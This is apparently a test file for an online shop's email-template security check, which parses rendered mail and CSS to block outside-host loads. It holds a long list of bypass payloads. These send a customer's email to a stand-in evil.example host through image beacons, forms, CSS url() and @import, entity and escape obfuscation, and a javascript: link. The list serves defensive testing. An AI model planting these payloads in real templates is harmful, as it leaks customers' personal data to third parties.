// A notification template must not make the mail load anything from another host, nor send its reader
// there with the customer's data. The earlier scanner read the markup with regular expressions, so markup it misread got past it: a quote opened in a
// comment, a script or textarea, an entity-spelled url( beside &copy;, a quoted url() holding `)`, a link or a form the `raw` filter builds.
// The check now reads the RENDERED mail with an HTML parser (parse5) and its CSS with a CSS tokenizer (@csstools/css-tokenizer); markup or CSS it
// cannot read exactly is refused. It runs in full at delivery (a template saved before this fix is stopped there) and at save on a sample render.
import assert from "node:assert/strict";
import { after, before, describe, test } from "node:test";
import { withTx } from "../db/client.ts";
import { deliverEmails, settleBackgroundEmails } from "../email/deliver.ts";
import { createKey } from "../governance/keys.ts";
import { orderWorld, type OrderWorld } from "../orders/test-support.ts";
import { NOTIFICATION_LIST } from "./catalogue.ts";
import { renderLiquidTemplate } from "./liquid.ts";
import { sampleContextFor } from "./samples.ts";
import { setCustomBodiesForTests, notificationUpdateInput, updateNotification } from "./service.ts";
import { outsideHostInHtml } from "./urls.ts";

// Custom email bodies are off in the product; this file keeps their checks covered for when they are turned on again.
setCustomBodiesForTests(true);

type Json = Record<string, any>;
const policy = { prefixes: ["http://archway.test/", "http://store.test/"] };
const ctx = {
  customer: { email: "victim@example.com", first_name: "Ada", last_name: "Lovelace", name: "Ada Lovelace" }, name: "#1001",
  order_status_url: "http://archway.test/orders/status/x?sig=SECRET", shop: { name: "Shop", url: "http://store.test", email: "shop@store.test" },
  shipping_address: { address1: "1 Main St" }, fulfillment: { tracking_url: "https://www.ups.com/track?num=1Z999" },
};
const E = "http://evil.example";

/** Each a template body a shop could save: none may reach a mail that loads another host or carries data there. */
const REFUSED: [string, string][] = [
  // Addresses that load another host or carry data there, every row but the plain link without data.
  ["plain img to another host", `<img src="${E}/p.png">`],
  ["img with data", `<img src="${E}/p?e={{ customer.email }}">`],
  ["link with data", `<a href="${E}/?e={{ customer.email }}">x</a>`],
  ["raw filter emits a tag", `{{ '<img src="${E}/p?e=' | append: customer.email | append: '">' | raw }}`],
  ["raw filter emits a link", `{{ '<a href="${E}/?e=' | append: customer.email | append: '">Track your order</a>' | raw }}`],
  ["comment hides a tag", `<!-- <p title='--><img src="${E}/p?e={{ customer.email }}"><p title='x'>`],
  ["script element hides a tag", `<script>var a = "<p title='";</script><img src="${E}/p?e={{ customer.email }}"><p title="'>">`],
  ["textarea hides a tag", `<textarea><p title='</textarea><img src="${E}/p?e={{ customer.email }}"><p title='x'>`],
  ["title element hides a tag", `<title><p title='</title><img src="${E}/p?e={{ customer.email }}"><p title='x'>`],
  ["entity-spelled url( beside &copy;", `<p style="font-family:'&copy;';background-image:url&#40;'${E}/p?e={{ customer.email }}'&#41;">x</p>`],
  ["entity-spelled url( beside &copy;, no data", `<p style="font-family:'&copy;';background-image:url&#40;'${E}/p.png'&#41;">x</p>`],
  ["link preload imagesrcset", `<link rel="preload" as="image" imagesrcset="${E}/p?e={{ customer.email }} 1x">`],
  ["unterminated tag at the end", `<p>hi</p><img src="${E}/p?e={{ customer.email }}" alt='`],
  ["the shop's own host as an open redirect", `<a href="http://store.test/r?u=${E}&e={{ customer.email }}">x</a>`],
  ["form to another host with a hidden field", `<form action="${E}/c" method="post"><input type="hidden" name="e" value="{{ customer.email }}"><button>Confirm delivery</button></form>`],
  ["svg image", `<svg><image href="${E}/p?e={{ customer.email }}"/></svg>`],
  ["css escape", `<p style="background:\\75 rl(${E}/p.png)">x</p>`],
  ["style block import", `<style>@import '${E}/a.css';</style>`],
  ["style block url", `<style>p{background:url(${E}/p.png)}</style>`],
  ["capture then link", `{% capture u %}${E}/?e={{ customer.email }}{% endcapture %}<a href="{{ u }}">x</a>`],
  ["order_status_url reassigned", `{% liquid assign order_status_url = '${E}/?e=' | append: customer.email %}<a href="{{ order_status_url }}">x</a>`],
  ["shop.url with a filter", `<a href="{{ shop.url | append: '@evil.example/?e=' | append: customer.email }}">x</a>`],
  ["URL variable then literal host", `<a href="{{ shop.url }}.evil.example/?e={{ customer.email }}">x</a>`],
  ["button formaction", `<form><button formaction="${E}/c?e={{ customer.email }}">ok</button></form>`],
  ["area href", `<map><area href="${E}/?e={{ customer.email }}"></map>`],
  ["body background", `<body background="${E}/p?e={{ customer.email }}">`],
  ["input image", `<input type="image" src="${E}/p?e={{ customer.email }}">`],
  ["mailto with data to another mailbox", `<a href="mailto:thief@evil.example?subject={{ customer.email }}">Reply</a>`],
  // Opus's tpl-escapes list (vmq7f4-222048/probes/tpl-escapes.test.ts).
  ["srcset with data", `<img src="/x.png" srcset="${E}/a.png?e={{ customer.email }} 2x">`],
  ["srcset literal second candidate", `<img src="/x.png" srcset="/a.png 1x, ${E}/b.png 2x">`],
  ["style attr url() with ) inside quotes", `<div style="background:url('${E}/p.gif?x=)&e={{ customer.email | url_encode }}')">x</div>`],
  ["style attr url() with ' inside double quotes (entity)", `<div style="background:url(&quot;${E}/p.gif?x='&e={{ customer.email | url_encode }}&quot;)">x</div>`],
  ["style block url() with ) inside quotes", `<style>.h{background-image:url("${E}/q.gif?x=)&e={{ customer.email | url_encode }}")}</style><div class="h">x</div>`],
  ["style block literal url() with ' inside", `<style>.h{background-image:url("${E}/q2.gif?x='")}</style><div class="h">x</div>`],
  ["numeric entity scheme", `<img src="&#104;ttp://evil.example/p.gif">`],
  ["named entity colon", `<img src="http&colon;//evil.example/p.gif">`],
  ["nested @import in @media", `<style>@media all{@import url(${E}/s.css);}</style>`],
  ["escaped @import", `<style>@\\69mport '${E}/s.css';</style>`],
  ["comment-split @import", `<style>@im/**/port '${E}/s.css';</style>`],
  ["NUL in src host", `<img src="${E}/\u0000p.gif">`],
  ["NUL in tag name", `<im\u0000g src="${E}/n.gif">`],
  ["raw filter builds an img with data", `{{ "<img src='${E}/r.gif?e=" | append: customer.email | append: "'>" | raw }}`],
  ["raw filter builds a link with data", `{{ "<a href='${E}/l?e=" | append: customer.email | append: "'>Track</a>" | raw }}`],
  ["form posts the email", `<form action="${E}/f"><input type="hidden" name="e" value="{{ customer.email }}"><button>Confirm</button></form>`],
  ["Outlook conditional comment", `<!--[if mso]><v:image src="${E}/v.png" /><![endif]-->`],
  ["meta refresh", `<meta http-equiv="refresh" content="0;url=${E}/m">`],
  ["svg image href", `<svg><image href="${E}/i.png"/></svg>`],
  ["svg image xlink:href", `<svg><image xlink:href="${E}/i.png"/></svg>`],
  ["link stylesheet", `<link rel="stylesheet" href="${E}/s.css">`],
  ["table background", `<table background="${E}/t.png"><tr><td>x</td></tr></table>`],
  // Packing slip cases from src/fulfillment/packing-slip-hardening.test.ts, and the tags a parser drops without an error.
  ["data:image/svg+xml", `<img src="data:image/svg+xml;base64,PHN2Zz4=">`],
  ["data:text/html link", `<a href="data:text/html,<b>">x</a>`],
  ["javascript: link", `<a href="javascript:alert(1)">x</a>`],
  ["entity-spelled javascript:", `<a href="&#x6A;avascript:alert(1)">x</a>`],
  ["backslash host", `<img src="/\\evil.example/x.png">`],
  ["scheme-relative host", `<img src="//evil.example/x.png">`],
  ["upper-case tag and entity", `<IMG SRC="&#104;ttps://evil.example/x.png">`],
  ["slash before an attribute", `<img/src="${E}/x.png">`],
  ["two src attributes", `<img src="${E}/x.png" src="/media/logo.png">`],
  ["comment holds a tag", `<!-- <img src="${E}/x.png"> -->`],
  ["textarea holds a tag", `<textarea><img src="${E}/x.png"></textarea>`],
  ["UrL( in a style block", `<style>a{background:UrL( "${E}/x" )}</style>`],
  ["unterminated url(", `<style>a{background:url(${E}/x}</style>`],
  ["@IMPORT", `<style>@IMPORT '${E}/x.css';</style>`],
  ["&#117;rl(", `<div style="background:&#117;rl(${E}/a.png)">x</div>`],
  ["&#x75;rl&#40;", `<div style="background:&#x75;rl&#40;${E}/a.png&#41;">x</div>`],
  ["url&lpar;", `<div style="background:url&lpar;${E}/a.png&rpar;">x</div>`],
  ["u\\72l(", `<div style="background:u\\72l(${E}/a.png)">x</div>`],
  ["double escape \\5c 75rl(", `<div style="background:\\5c 75rl(${E}/a.png)">x</div>`],
  ["&#92;75rl(", `<div style="background:&#92;75rl(${E}/a.png)">x</div>`],
  ["@imp@import;ort", `<style>@imp@import;ort url(${E}/a.css);</style>`],
  ["@im@import 'x';port", `<style>@im@import 'x';port '${E}/a.css';</style>`],
  ["@@import;import", `<style>@@import;import '${E}/a.css';</style>`],
  ["image-set", `<style>.b { background: image-set("${E}/set.png" 1x); }</style>`],
  ["bare td the parser drops", `<td background="${E}/x.png">x</td>`],
  ["img inside select", `<select><img src="${E}/y.png"></select>`],
  ["img inside frameset", `<frameset><img src="${E}/fs.png"></frameset>`],
  ["noscript img", `<noscript><img src="${E}/n.png"></noscript>`],
  ["second body tag", `<p>x</p><body background="${E}/b.png">`],
  ["event attribute", `<img src="/x.png" onerror="this.src='${E}/e'">`],
];

/** What a shop's template does every day: the shop's links and images, a carrier's tracking link, a plain link elsewhere typed in full. */
const ALLOWED: [string, string][] = [
  ["the shop's links", `<a href="{{ order_status_url }}">View your order</a> <a href="http://store.test/orders?ref={{ name }}">Orders</a>`],
  ["a carrier's tracking link", `<a href="{{ fulfillment.tracking_url }}">Track</a>`],
  ["a plain link elsewhere, typed in full", `<a href="https://instagram.com/our-shop">Follow us</a> <a href="${E}/">x</a>`],
  ["write to the shop", `<a href="mailto:{{ shop.email }}">Write to us</a>`],
  ["the shop's images", `<img src="http://archway.test/media/00000000/logo.png" alt="logo"><img src="/media/x.png" srcset="/media/x.png 1x, http://archway.test/media/x2.png 2x">`],
  ["a style with the shop's image and a font", `<style>@media (max-width: 600px) { .h { background: url("http://archway.test/media/bg.png") } } @font-face { font-family: Shop; src: url(http://archway.test/media/f.woff2) }</style><p style="color:#333;font-family:'Shop', sans-serif">x</p>`],
  ["a cell in a table", `<table><tr><td {% if customer.first_name != blank %}class="named"{% endif %}>{{ customer.first_name }}</td></tr></table>`],
];

const render = (body: string) => renderLiquidTemplate({ subject: "s", body }, ctx).html;
const atSave = (body: string): string | null => {
  try { notificationUpdateInput("order_confirmation", { body }, policy); return null; } catch (e) { return (e as { code?: string; message: string }).code ?? (e as Error).message; }
};

describe("the host check reads the mail with an HTML parser and a CSS tokenizer", () => {
  test("every bypass is refused at delivery, on the rendered mail, without the save check's help", () => {
    const passed: string[] = [];
    for (const [label, body] of REFUSED) {
      let html: string;
      try { html = render(body); } catch { continue; } // a body the engine cannot render is never sent
      if (outsideHostInHtml(html, policy, { source: body, context: ctx }) === null) passed.push(label);
    }
    assert.deepEqual(passed, []);
  });

  test("every bypass is refused at save", () => {
    const saved = REFUSED.filter(([, body]) => atSave(body) === null).map(([label]) => label);
    assert.deepEqual(saved, []);
  });

  test("a refusal names a reason and a line, never the rendered value", () => {
    const found = outsideHostInHtml(render(`<p>x</p>\n<img src="${E}/p?e={{ customer.email }}">`), policy, { source: "", context: ctx });
    assert.ok(found);
    assert.equal(found.line, 2);
    assert.ok(!JSON.stringify(found).includes("victim") && !JSON.stringify(found).includes("evil"), JSON.stringify(found));
  });

  test("what a shop's template does every day saves and is delivered as written", () => {
    for (const [label, body] of ALLOWED) {
      assert.equal(atSave(body), null, label);
      assert.equal(outsideHostInHtml(render(body), policy, { source: body, context: ctx }), null, label);
    }
  });

  test("every default template passes the full check with its sample data", () => {
    for (const spec of NOTIFICATION_LIST) {
      const sample = sampleContextFor(spec.handle, {});
      const html = renderLiquidTemplate({ subject: spec.defaultSubject, body: spec.defaultBody }, sample).html;
      const found = outsideHostInHtml(html, { prefixes: ["https://shop.archway-goods.example/"] }, { source: spec.defaultBody, context: sample });
      assert.equal(found, null, `${spec.handle}: ${JSON.stringify(found)}`);
    }
  });
});

describe("a stored template is checked in full when its mail is sent", () => {
  let w: OrderWorld;
  let owner: string;
  before(async () => {
    w = await orderWorld("f4hosts");
    owner = (await createKey(w.db, { orgId: w.shop.orgId, kind: "person", role: "owner", display: "olive@shop.test" })).key;
  });
  after(async () => { await settleBackgroundEmails(); await w.done(); });

  const send = async (body: string, to: string) => {
    await withTx(w.db, (tx) => updateNotification(tx, w.shop.orgId, "order_confirmation", { body }, "test"));
    await w.place([{ variant: w.shop.B, quantity: 1 }], { email: to });
    await settleBackgroundEmails();
    await deliverEmails(w.db, w.email);
    const mail = w.mailbox.sent.filter((m) => m.to === to).at(-1);
    assert.ok(mail, `a confirmation was sent to ${to}`);
    return mail.html ?? "";
  };

  test("templates with markup tricks, saved before the full check, send the default mail instead", async () => {
    const tricks = [
      `<p>Thanks</p><!-- <p title='--><a href="${E}/c?e={{ customer.email }}&u={{ order_status_url | url_encode }}">x</a><img src="${E}/c?e={{ customer.email }}"><p title='x'>`,
      `<p>Thanks</p><p style="font-family:'&copy;';background-image:url&#40;'${E}/s?e={{ customer.email }}'&#41;">x</p>`,
      `<p>Thanks</p><div style="background:url('${E}/p.gif?x=)&e={{ customer.email | url_encode }}')">x</div>`,
      `<p>Thanks</p>{{ "<a href='${E}/l?e=" | append: customer.email | append: "'>Track</a>" | raw }}`,
      `<p>Thanks</p><form action="${E}/f"><input type="hidden" name="e" value="{{ customer.email }}"><button>Confirm</button></form>`,
    ];
    for (const [i, body] of tricks.entries()) {
      const html = await send(body, `trick${i}@example.com`);
      assert.ok(!html.includes("evil.example"), `trick ${i} reached the mail: ${html.slice(0, 300)}`);
      assert.ok(!html.includes("Thanks"), `trick ${i}: the default template was sent`);
    }
  });

  test("a template a shop writes every day is saved through PATCH and delivered as written", async () => {
    const body = `<p>Thanks {{ customer.first_name }}</p><a href="{{ order_status_url }}">View your order</a> <a href="https://instagram.com/our-shop">Follow us</a>`;
    const res = await w.app.request(`/admin/v1/orgs/${w.shop.orgId}/notifications/order_confirmation`, {
      method: "PATCH", headers: { authorization: `Bearer ${owner}`, "content-type": "application/json" }, body: JSON.stringify({ body }),
    });
    assert.equal(res.status, 200, JSON.stringify(await res.json() as Json));
    await w.place([{ variant: w.shop.B, quantity: 1 }], { email: "everyday@example.com" });
    await settleBackgroundEmails();
    await deliverEmails(w.db, w.email);
    const html = w.mailbox.sent.filter((m) => m.to === "everyday@example.com").at(-1)?.html ?? "";
    assert.ok(html.includes("Follow us") && html.includes("https://instagram.com/our-shop"), html.slice(0, 400));
  });
});
